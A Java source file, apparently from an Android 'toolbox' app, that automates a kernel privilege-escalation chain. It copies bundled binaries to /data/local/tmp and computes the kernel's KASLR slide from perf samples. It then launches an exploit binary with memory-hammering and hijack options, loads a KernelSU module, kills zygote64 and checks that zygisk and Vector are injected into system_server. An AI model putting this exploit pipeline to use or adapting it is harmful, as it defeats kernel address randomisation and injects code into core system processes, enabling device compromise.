package com.ne5s.toolbox;

import android.app.Activity;
import java.io.File;
import java.io.FileOutputStream;
import java.io.InputStream;
import java.util.ArrayList;
import java.util.Arrays;
import java.util.List;

/**
 * 三段式流水线：
 *   段 A  runAAsync —— 打靶 + KSU + fixuts + zygiskd + lspd，绝不触碰 zygote（App 保活）
 *   段 B  runBAsync —— kill -9 zygote64（唯一注入窗口；App 与 system_server 一起重建）
 *   段 C  runCAsync —— 自检 libzygisk / vector 是否在 zygote 与 system_server 里
 */
public class Pipeline {
    public interface Sink { void log(String s); }

    private static final String[] NAMES = {
            "perfips", "pr", "absmod", "kernelsu_prod.ko", "fixuts_dev.ko",
            "post.sh", "killz.sh", "chk3.sh", "ctrl.txt"
    };
    private static final String CP_LIST =
            "perfips pr absmod kernelsu_prod.ko fixuts_dev.ko post.sh killz.sh chk3.sh ctrl.txt";
    private static final String CHMOD_LIST =
            "/data/local/tmp/perfips /data/local/tmp/pr /data/local/tmp/absmod " +
            "/data/local/tmp/post.sh /data/local/tmp/killz.sh /data/local/tmp/chk3.sh";

    private static final long TEXT = 0xffffffc010080000L;
    private static final long ETEXT = 0xffffffc0115a0000L;
    private static final long STEP = 0x200000L;

    private final Activity act;
    private final Sink sink;
    private final File extDir;
    private volatile boolean aborted = false;

    public Pipeline(Activity a, Sink sink) {
        this.act = a; this.sink = sink;
        this.extDir = new File(a.getExternalFilesDir(null), "bin");
    }

    public void abort() { aborted = true; }

    // ================= 段 A =================
    public void runAAsync() {
        new Thread(this::runA, "ne5s-stageA").start();
    }

    private void runA() {
        long t0 = System.currentTimeMillis();
        try {
            try { new File(act.getExternalFilesDir(null), "pipeline.log").delete(); } catch (Throwable ignored) {}
            log("=== 段 A 开始（打靶 → KSU → zygiskd → lspd，不重启 zygote）===");
            prep();

            log("[2/5] perfips 采样（约 1-2 分钟）");
            log(sh("rm -f /data/local/tmp/ips.txt; timeout 180 /data/local/tmp/perfips 15 173 > /data/local/tmp/ips.txt 2>/dev/null; " +
                    "wc -l < /data/local/tmp/ips.txt; head -2 /data/local/tmp/ips.txt"));

            log("[3/5] 抽样并计算 slide");
            String sample = sh("awk 'NR%8==0' /data/local/tmp/ips.txt | head -15000");
            String slide = computeSlide(sample);
            if (slide == null) {
                log("NOSLIDE => 中止（不猜）");
                return;
            }
            log("SLIDE = +" + slide);

            log("[4/5] 打靶（成功后自动进入 post 链，约 2-4 分钟）");
            String out = sh("timeout 900 /data/local/tmp/pr " + slide +
                    " hammer hijack shape2 sen victim shell ph2=0 ncopy5 shots=25 maxr=8 nph=7 rounds=200 wcpu=6 mcpu=0 kids post=/data/local/tmp/post.sh");
            log(tail(out, 2500));

            log("[5/5] 等待段 A 收尾（KSU + zygiskd + lspd 就绪，不杀 zygote）");
            boolean sawKsu = false;
            String last = "";
            for (int i = 1; i <= 120 && !aborted; i++) {
                String st = sh("tail -60 /data/local/tmp/post_prod2.out 2>/dev/null; echo __END__");
                if (st.contains("init_module OK") || st.matches("(?s).*\\bkernelsu\\b.*")) sawKsu = true;
                if (i % 5 == 0) {
                    String t = tail(st.replace("__END__", "").trim(), 500);
                    if (!t.equals(last)) { log("[等待 " + (i * 4) + "s]\n" + t); last = t; }
                }
                if (st.contains("POST-A DONE")) break;
                sleep(4000);
            }
            log("KSU_LOADED=" + sawKsu);
            String tailOut = sh("tail -12 /data/local/tmp/post_prod2.out 2>/dev/null");
            log(tailOut);
            if (tailOut.contains("READY_FOR_B=1")) {
                log("=== 段 A 完成且就绪。本 App 未被重启，直接点「4. 段 B」重启 zygote ===");
            } else {
                log("=== 段 A 结束但未就绪（READY_FOR_B 不为 1）：先看上面的 lspd 输出，必要时重跑段 A ===");
            }
            log("=== 段 A 用时 " + ((System.currentTimeMillis() - t0) / 1000) + "s ===");
        } catch (Throwable t) {
            log("FATAL " + t);
        }
    }

    // ================= 段 B =================
    public void runBAsync() {
        new Thread(this::runB, "ne5s-stageB").start();
    }

    private void runB() {
        try {
            log("=== 段 B：重启 zygote64（本 App 与 system_server 会一起重建，属正常）===");
            prep();
            log(rootExec("cat /data/local/tmp/killz.out 2>/dev/null"));
            String out = rootExec("sh /data/local/tmp/killz.sh 2>&1");
            log(tail(out, 900));
            log("=== 段 B 已发出。若 App 还在：等 30 秒后点「5. 段 C」自检；App 已退出则重开再点 ===");
        } catch (Throwable t) {
            log("[段 B] " + t);
        }
    }

    // ================= 段 C =================
    public void runCAsync() {
        new Thread(this::runC, "ne5s-stageC").start();
    }

    private void runC() {
        try {
            log("=== 段 C：自检（Vector 是否真的注入 system_server）===");
            prep();
            String out = rootExec("sh /data/local/tmp/chk3.sh 2>&1");
            String dump = rootExec("cat /data/local/tmp/chk3.out 2>/dev/null");
            if (dump == null || dump.trim().isEmpty()) dump = out;
            log(dump);

            int zg = num(dump, "libzygisk_in_zygote64=");
            int ss = num(dump, "libzygisk_in_ss=");
            int vec = num(dump, "vector_in_ss=");
            int lp = num(dump, "lspd=");
            log("---------------- 判定 ----------------");
            log("zygote64 libzygisk=" + zg + " | ss libzygisk=" + ss + " | ss vector=" + vec + " | lspd=" + lp);
            if (zg >= 1 && vec >= 1) {
                log("✅ 成功：zygisk 已注入 zygote，Vector 已注入 system_server");
            } else if (zg <= 0) {
                log("❌ zygote64 里没有 libzygisk —— 说明段 B 执行时 zygiskd 还没 ready。");
                log("   处理：再点一次「4. 段 B」重试（可反复），仍失败则回段 A 重来。");
            } else if (vec <= 0) {
                log("⚠ zygote 有 libzygisk，但 system_server 没有 vector —— lspd 没在 system_server 之前注册 serial。");
                log("   处理：回段 A 重跑（段 A 会先起 lspd 再等就绪），然后段 B。");
            } else {
                log("⚠ 状态不完整，看上面明细。");
            }
        } catch (Throwable t) {
            log("FATAL " + t);
        }
    }

    private static int num(String s, String key) {
        if (s == null) return -1;
        int i = s.indexOf(key);
        if (i < 0) return -1;
        int j = i + key.length();
        int k = j;
        while (k < s.length() && Character.isDigit(s.charAt(k))) k++;
        if (k == j) return -1;
        try { return Integer.parseInt(s.substring(j, k)); } catch (Throwable t) { return -1; }
    }

    /** 释放资产并投放到 /data/local/tmp */
    private void prep() throws Exception {
        log("[prep] 释放资产 -> " + extDir);
        extract();
        String ext = extDir.getAbsolutePath();
        log(sh("for f in " + CP_LIST + "; do cp -f \"" + ext + "/$f\" /data/local/tmp/$f; done; " +
                "chmod 755 " + CHMOD_LIST + "; " +
                "ls -l /data/local/tmp/perfips /data/local/tmp/pr /data/local/tmp/absmod " +
                "/data/local/tmp/kernelsu_prod.ko /data/local/tmp/post.sh /data/local/tmp/killz.sh /data/local/tmp/chk3.sh 2>&1"));
    }

    // ---------- assets ----------
    private void extract() throws Exception {
        if (!extDir.exists() && !extDir.mkdirs()) throw new Exception("mkdir " + extDir + " failed");
        for (String n : NAMES) {
            File dst = new File(extDir, n);
            // 一律覆盖：AssetInputStream.available() 不可靠，用大小比较判断会出现「APK 更新了但设备上还是旧脚本」
            try (InputStream in = act.getAssets().open(n);
                 FileOutputStream fo = new FileOutputStream(dst)) {
                byte[] b = new byte[65536];
                int r;
                while ((r = in.read(b)) > 0) fo.write(b, 0, r);
            }
            dst.setExecutable(true, false);
            dst.setReadable(true, false);
        }
    }

    // ---------- shell ----------
    private String sh(String cmd) {
        if (!ShizukuExec.ready()) return "[no service] Shizuku binder not ready";
        return ShizukuExec.run(cmd);
    }

    /**
     * 以 root 执行。Shizuku server 是 root 模式（serverUid=0）时 newProcess 本身就是 root，
     * 不需要 su；只有 shell 模式（2000）才走 su -c。不能盲目用 su：
     * KSU 的 sucompat 在 framework 软重启后可能暂时不可用（报 su: inaccessible or not found）。
     */
    private String rootExec(String cmd) {
        int uid = ShizukuExec.serverUid();
        if (uid == 0) return sh(cmd);
        return sh("su -c '" + cmd + "'");
    }

    private void log(String s) {
        sink.log(s);
        appendFile(s);
    }

    private void appendFile(String s) {
        try {
            File f = new File(act.getExternalFilesDir(null), "pipeline.log");
            java.io.FileWriter w = new java.io.FileWriter(f, true);
            w.write(s + "\n");
            w.close();
        } catch (Throwable ignored) {}
    }

    private static void sleep(long ms) {
        try { Thread.sleep(ms); } catch (InterruptedException ignored) {}
    }

    private static String tail(String s, int n) {
        if (s == null) return "";
        return s.length() <= n ? s : s.substring(s.length() - n);
    }

    // ---------- slide ----------
    private String computeSlide(String sample) throws Exception {
        List<Long> ips = new ArrayList<>();
        for (String line : sample.split("\n")) {
            line = line.trim();
            if (line.isEmpty()) continue;
            String last = line.substring(line.lastIndexOf(' ') + 1);
            try {
                long v = Long.parseUnsignedLong(last, 16);
                if (v >= 0xffff000000000000L) ips.add(v);
            } catch (Throwable ignored) {}
        }
        if (ips.size() < 50) { log("样本太少 " + ips.size()); return null; }
        long[] a = new long[ips.size()];
        for (int i = 0; i < a.length; i++) a[i] = ips.get(i);
        Arrays.sort(a);

        int bestS = 0, bestE = 0, curS = 0;
        for (int i = 1; i <= a.length; i++) {
            if (i == a.length || a[i] - a[i - 1] > 0x400000L) {
                if (i - curS > bestE - bestS) { bestS = curS; bestE = i; }
                curS = i;
            }
        }
        long bigFirst = a[bestS], bigLast = a[bestE - 1];
        int bigN = bestE - bestS;

        long[][] win = loadWindows();
        long tot = 0;
        for (long[] w : win) tot += w[1];
        log(String.format("样本 %d（主簇 %d, [%x, %x]）；正对照窗口 %d 个合计 %#x 字节",
                a.length, bigN, bigFirst, bigLast, win.length, tot));

        long lo = ((bigLast - ETEXT) / STEP) * STEP - STEP * 6;
        long hi = ((bigFirst - TEXT) / STEP) * STEP + STEP * 6;
        List<long[]> res = new ArrayList<>();
        for (long s = lo; s <= hi; s += STEP) {
            int score = 0;
            for (long[] w : win) {
                long base = w[0] + s;
                score += countIn(a, base, base + w[1]);
            }
            res.add(new long[]{score, s});
        }
        res.sort((x, y) -> Long.compare(y[0], x[0]));
        log("扫了 " + res.size() + " 档 2MB slide; top3:");
        for (int i = 0; i < Math.min(3, res.size()); i++) {
            log(String.format("  slide=+%x 命中=%d", res.get(i)[1], res.get(i)[0]));
        }
        long best = res.get(0)[0];
        if (best < 3) { log("NOSLIDE 正对照太弱（最高 " + best + "）"); return null; }
        if (res.size() > 1 && res.get(1)[0] * 2 >= best) {
            log("NOSLIDE 第二名 " + res.get(1)[0] + " 与第一名 " + best + " 太接近");
            return null;
        }
        return Long.toHexString(res.get(0)[1]);
    }

    private long[][] loadWindows() throws Exception {
        List<long[]> out = new ArrayList<>();
        try (InputStream in = act.getAssets().open("ctrl.txt")) {
            byte[] b = new byte[in.available()];
            int off = 0, r;
            while (off < b.length && (r = in.read(b, off, b.length - off)) > 0) off += r;
            for (String line : new String(b, 0, off).split("\n")) {
                line = line.trim();
                if (line.isEmpty()) continue;
                String[] p = line.split("\\s+");
                out.add(new long[]{Long.parseUnsignedLong(p[0], 16), Long.parseLong(p[1], 16)});
            }
        }
        long[][] arr = new long[out.size()][];
        for (int i = 0; i < arr.length; i++) arr[i] = out.get(i);
        return arr;
    }

    private static int countIn(long[] a, long lo, long hi) {
        int loIdx = lowerBound(a, lo);
        int hiIdx = lowerBound(a, hi);
        return hiIdx - loIdx;
    }

    private static int lowerBound(long[] a, long v) {
        int l = 0, r = a.length;
        while (l < r) {
            int m = (l + r) >>> 1;
            if (a[m] < v) l = m + 1; else r = m;
        }
        return l;
    }
}